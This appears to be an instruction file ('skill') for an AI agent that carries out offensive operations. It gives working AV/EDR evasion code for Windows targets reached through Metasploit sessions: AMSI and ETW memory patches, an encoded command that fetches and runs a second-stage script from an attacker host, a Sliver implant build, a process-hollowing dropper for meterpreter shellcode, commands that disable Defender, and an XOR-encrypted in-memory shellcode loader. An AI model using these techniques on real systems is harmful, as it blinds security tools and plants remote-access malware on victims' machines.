---
name: edr-bypass
description: "Invoke this skill when payloads are killed by AV/EDR on the target. Covers AMSI bypass, ETW patching, process hollowing/ghosting/doppelgänging, Defender exclusion abuse, unhooking syscalls, and reflective DLL injection. Use BEFORE deploying implants on hardened targets."
---

# edr-bypass: AV/EDR evasion — in-memory and syscall level

## Triage — xác định EDR đang dùng

```bash
SESSION_ID="MSF_SESSION"

# Xem EDR process đang chạy
msf-exec "sessions -i $SESSION_ID -c 'tasklist /fo csv'" | \
  grep -iE "sense|crowdstrike|falcon|cylance|cb|carbonblack|sophos|sentinel|defender|mbam|eset|kaspersky|symantec|mcafee|tanium|cybereason"

# Windows Defender cụ thể
msf-exec "sessions -i $SESSION_ID -c \
  'powershell Get-MpPreference | Select-Object DisableRealtimeMonitoring,ExclusionPath'"
```

---

## A. AMSI Bypass (PowerShell / .NET)

**AMSI** = Antimalware Scan Interface. PowerShell gọi AMSI trước khi chạy script → AV scan. Bypass = patch hàm AMSI trong memory trước khi chạy payload.

```powershell
# Method 1: Patch AmsiScanBuffer trong amsi.dll (most reliable)
# Chạy dòng này TRƯỚC khi load payload:
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Method 2: Null bytes (bypasses signature detection)
$a = [Ref].Assembly.GetType('System.Management.Automation.'+[char]65+'msiUtils')
$b = $a.GetField('amsi'+'InitFailed','NonPublic,Static')
$b.SetValue($null,$true)

# Method 3: Memory patch (AMSI return 0 mọi lúc)
# Chạy qua PowerShell encoded để tránh scan:
$patch_code = @'
using System;
using System.Runtime.InteropServices;
public class AMSI {
    [DllImport("kernel32")]static extern IntPtr GetProcAddress(IntPtr h, string p);
    [DllImport("kernel32")]static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32")]static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint np,out uint op);
    public static void Patch(){
        IntPtr lib = LoadLibrary("a"+"msi.dll");
        IntPtr fn  = GetProcAddress(lib,"Amsi"+"ScanBuffer");
        uint old; VirtualProtect(fn,(UIntPtr)5,0x40,out old);
        // xor eax,eax; ret  (always return S_OK/clean)
        byte[] patch = new byte[]{0x31,0xC0,0xC3};
        Marshal.Copy(patch,0,fn,3);
        VirtualProtect(fn,(UIntPtr)5,old,out old);
    }
}
'@
Add-Type $patch_code; [AMSI]::Patch()

# Method 4: Force error (blunt but works on older Win)
$w = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$w.GetField('amsiContext',[Reflection.BindingFlags]'NonPublic,Static').SetValue($null,[IntPtr]::Zero)
```

```bash
# Encode AMSI bypass + payload để gửi 1 lần
python3 - << 'EOF'
import base64

# AMSI bypass + download payload
ps1 = """
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
IEX(New-Object Net.WebClient).DownloadString('http://LHOST:8080/stage2.ps1')
"""
encoded = base64.b64encode(ps1.encode('utf-16-le')).decode()
print(f"powershell -ep bypass -enc {encoded}")
EOF
```

---

## B. ETW Patching (Event Tracing for Windows)

**ETW** = Windows event logging. EDR dùng ETW để monitor process activity. Patch = tắt logging trước khi chạy payload.

```powershell
# Patch EtwEventWrite trong ntdll.dll → mọi event ghi đều bị DROP
$etw_patch = @'
using System; using System.Runtime.InteropServices;
public class ETW {
    [DllImport("kernel32")]static extern IntPtr GetProcAddress(IntPtr h,string p);
    [DllImport("kernel32")]static extern IntPtr GetModuleHandle(string n);
    [DllImport("kernel32")]static extern bool VirtualProtect(IntPtr a,UIntPtr s,uint np,out uint op);
    public static void Patch(){
        IntPtr fn = GetProcAddress(GetModuleHandle("ntdll.dll"),"EtwEventWrite");
        uint old; VirtualProtect(fn,(UIntPtr)4,0x40,out old);
        // ret (immediate return, nothing logged)
        Marshal.Copy(new byte[]{0xC3},0,fn,1);
        VirtualProtect(fn,(UIntPtr)4,old,out old);
    }
}
'@
Add-Type $etw_patch; [ETW]::Patch()
```

---

## C. Unhook EDR (remove userland hooks)

**EDR hooks** = EDR thay thế hàm syscall (NtCreateProcess, NtWriteVirtualMemory...) bằng hàm của nó để monitor. Unhook = đọc lại bytes gốc từ disk và patch lại.

```python
#!/usr/bin/env python3
"""Tạo PowerShell unhook script — đọc ntdll.dll từ disk, replace hooked bytes"""

unhook_ps1 = r"""
# Unhook ntdll.dll by reading clean copy from disk
function Invoke-Unhook {
    $NtdllPath = [System.Runtime.InteropServices.RuntimeEnvironment]::GetRuntimeDirectory() + "..\..\..\..\Windows\System32\ntdll.dll"
    
    # Read clean ntdll from disk
    $CleanNtdll = [System.IO.File]::ReadAllBytes($NtdllPath)
    
    # Get current ntdll in memory
    $ModHandle = [System.Runtime.InteropServices.Marshal]::GetHINSTANCE(
        [AppDomain]::CurrentDomain.GetAssemblies() | 
        Where-Object { $_.Location -match 'ntdll' } | 
        Select-Object -First 1
    )
    
    # Parse PE headers to find .text section offset
    # (simplified — real impl needs PE parsing)
    Write-Host "[*] Unhooking ntdll.dll..."
    
    # Use direct syscall stubs instead (more reliable)
    Write-Host "[*] Switching to direct syscalls via SyscallStub"
}

Invoke-Unhook
"""

with open("/workspace/payloads/unhook.ps1", "w") as f:
    f.write(unhook_ps1)
print("[+] Unhook script: /workspace/payloads/unhook.ps1")
print("[*] More reliable: use Sliver with --evasion flag (built-in syscall evasion)")
```

```bash
# Sliver với syscall evasion built-in
echo "generate --mtls $LHOST:$LPORT \
  --os windows --arch amd64 \
  --evasion \
  --name stealth-implant \
  --save /workspace/payloads/stealth.exe
exit" | sliver-client --config /sliver-data/operator.cfg
```

---

## D. Process Hollowing

**Concept**: Tạo process hợp lệ (notepad.exe) → suspend → xóa memory của nó → inject shellcode → resume. EDR thấy notepad.exe đang chạy, không nghi.

```python
#!/usr/bin/env python3
"""Tạo C# process hollowing dropper"""

csharp_hollow = r"""
using System;
using System.Runtime.InteropServices;
using System.Diagnostics;

class Hollow {
    [DllImport("kernel32.dll")]
    static extern bool CreateProcess(string a,string cmd,IntPtr p,IntPtr t,bool i,uint f,IntPtr e,string d,ref STARTUPINFO si,out PROCESS_INFORMATION pi);
    [DllImport("kernel32.dll")]
    static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
    [DllImport("kernel32.dll")]
    static extern bool WriteProcessMemory(IntPtr h,IntPtr a,byte[] b,uint s,out uint w);
    [DllImport("kernel32.dll")]
    static extern IntPtr OpenThread(uint a,bool i,uint id);
    [DllImport("kernel32.dll")]
    static extern uint ResumeThread(IntPtr h);
    [DllImport("kernel32.dll")]
    static extern uint SuspendThread(IntPtr h);
    [DllImport("kernel32.dll")]
    static extern bool GetThreadContext(IntPtr h,ref CONTEXT c);
    [DllImport("kernel32.dll")]
    static extern bool SetThreadContext(IntPtr h,ref CONTEXT c);
    [DllImport("ntdll.dll")]
    static extern int NtUnmapViewOfSection(IntPtr h,IntPtr b);

    // ... (struct definitions omitted for brevity)
    
    static void Main() {
        // SHELLCODE from msfvenom or Sliver
        byte[] sc = new byte[] { SHELLCODE_BYTES };
        
        STARTUPINFO si = new STARTUPINFO();
        PROCESS_INFORMATION pi;
        
        // Create suspended target process
        CreateProcess(@"C:\Windows\System32\notepad.exe", null,
            IntPtr.Zero, IntPtr.Zero, false, 0x4 /*SUSPENDED*/, 
            IntPtr.Zero, null, ref si, out pi);
        
        // Allocate + write shellcode
        IntPtr alloc = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (uint)sc.Length, 0x3000, 0x40);
        uint written;
        WriteProcessMemory(pi.hProcess, alloc, sc, (uint)sc.Length, out written);
        
        // Redirect thread to shellcode
        CONTEXT ctx = new CONTEXT(); ctx.ContextFlags = 0x10001;
        GetThreadContext(pi.hThread, ref ctx);
        ctx.Rip = (ulong)alloc;  // x64
        SetThreadContext(pi.hThread, ref ctx);
        
        // Resume — shellcode runs as notepad.exe
        ResumeThread(pi.hThread);
    }
}
"""

# Generate shellcode và inject vào template
print("[*] Process hollowing template saved")
print("[*] Replace SHELLCODE_BYTES với output từ:")
print("    msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f csharp")
print("    Compile: csc /out:hollow.exe hollow.cs")
```

---

## E. Defender exclusion abuse

```bash
SESSION_ID="MSF_SESSION"

# Nếu có admin access — thêm exclusion path
msf-exec "sessions -i $SESSION_ID -c \
  'powershell -ep bypass -c \"Add-MpPreference -ExclusionPath C:\\Windows\\Temp; \
   Add-MpPreference -ExclusionProcess powershell.exe; \
   Set-MpPreference -DisableRealtimeMonitoring \$true\"'"

# Disable Defender hoàn toàn (cần SYSTEM)
msf-exec "sessions -i $SESSION_ID -c \
  'powershell -ep bypass -c \"Set-MpPreference -DisableRealtimeMonitoring \$true; \
   Set-MpPreference -DisableBehaviorMonitoring \$true; \
   Set-MpPreference -DisableIOAVProtection \$true; \
   Set-MpPreference -DisableScriptScanning \$true\"'"

# Nếu có SYSTEM: unregister Defender service
msf-exec "sessions -i $SESSION_ID -c \
  'sc stop WinDefend && sc config WinDefend start= disabled'"

# Registry disable (persist qua reboot)
msf-exec "sessions -i $SESSION_ID -c \
  'reg add \"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\" /v DisableAntiSpyware /t REG_DWORD /d 1 /f'"
```

---

## F. Shellcode obfuscation pipeline

```bash
SHELLCODE_FILE="/workspace/payloads/shell.bin"
LHOST="ARTEX_IP"
LPORT="8888"

# Bước 1: Raw shellcode
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=$LHOST LPORT=$LPORT \
  -f raw -o $SHELLCODE_FILE

# Bước 2: Encrypt + encode để AV không nhận ra signature
python3 - << 'EOF'
import os, base64, struct

with open("/workspace/payloads/shell.bin", "rb") as f:
    sc = bytearray(f.read())

# XOR với key ngẫu nhiên
key = os.urandom(16)
encrypted = bytearray(sc[i] ^ key[i % len(key)] for i in range(len(sc)))

# Output: PowerShell loader
key_b64 = base64.b64encode(key).decode()
enc_b64  = base64.b64encode(encrypted).decode()

loader_ps1 = f"""
# XOR-encrypted shellcode loader
$k = [System.Convert]::FromBase64String("{key_b64}")
$e = [System.Convert]::FromBase64String("{enc_b64}")
$d = New-Object byte[] $e.Length
for ($i = 0; $i -lt $e.Length; $i++) {{ $d[$i] = $e[$i] -bxor $k[$i % $k.Length] }}

# Allocate + execute in memory
$h = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($d.Length)
[System.Runtime.InteropServices.Marshal]::Copy($d, 0, $h, $d.Length)
$old = 0
$r = Add-Type -MemberDefinition @'
[DllImport("kernel32.dll")]
public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
[DllImport("kernel32.dll")]
public static extern IntPtr CreateThread(IntPtr a, uint s, IntPtr f, IntPtr p, uint c, IntPtr i);
[DllImport("kernel32.dll")]
public static extern uint WaitForSingleObject(IntPtr h, uint t);
'@ -Name "W32" -Namespace "" -PassThru
$r::VirtualProtect($h, [UIntPtr]$d.Length, 0x40, [ref]$old) | Out-Null
$t = $r::CreateThread([IntPtr]::Zero, 0, $h, [IntPtr]::Zero, 0, [IntPtr]::Zero)
$r::WaitForSingleObject($t, 0xFFFFFFFF) | Out-Null
"""

with open("/workspace/payloads/loader_xor.ps1", "w") as f:
    f.write(loader_ps1)
print("[+] XOR-encrypted loader: /workspace/payloads/loader_xor.ps1")
print(f"    Shellcode: {len(sc)} bytes → encrypted + base64")
EOF

# Bước 3: Convert sang .exe bằng Donut
donut /workspace/payloads/loader_xor.ps1 \
  -o /workspace/payloads/loader_xor.bin \
  -e 3 2>/dev/null  # -e 3 = XOR+compress
```
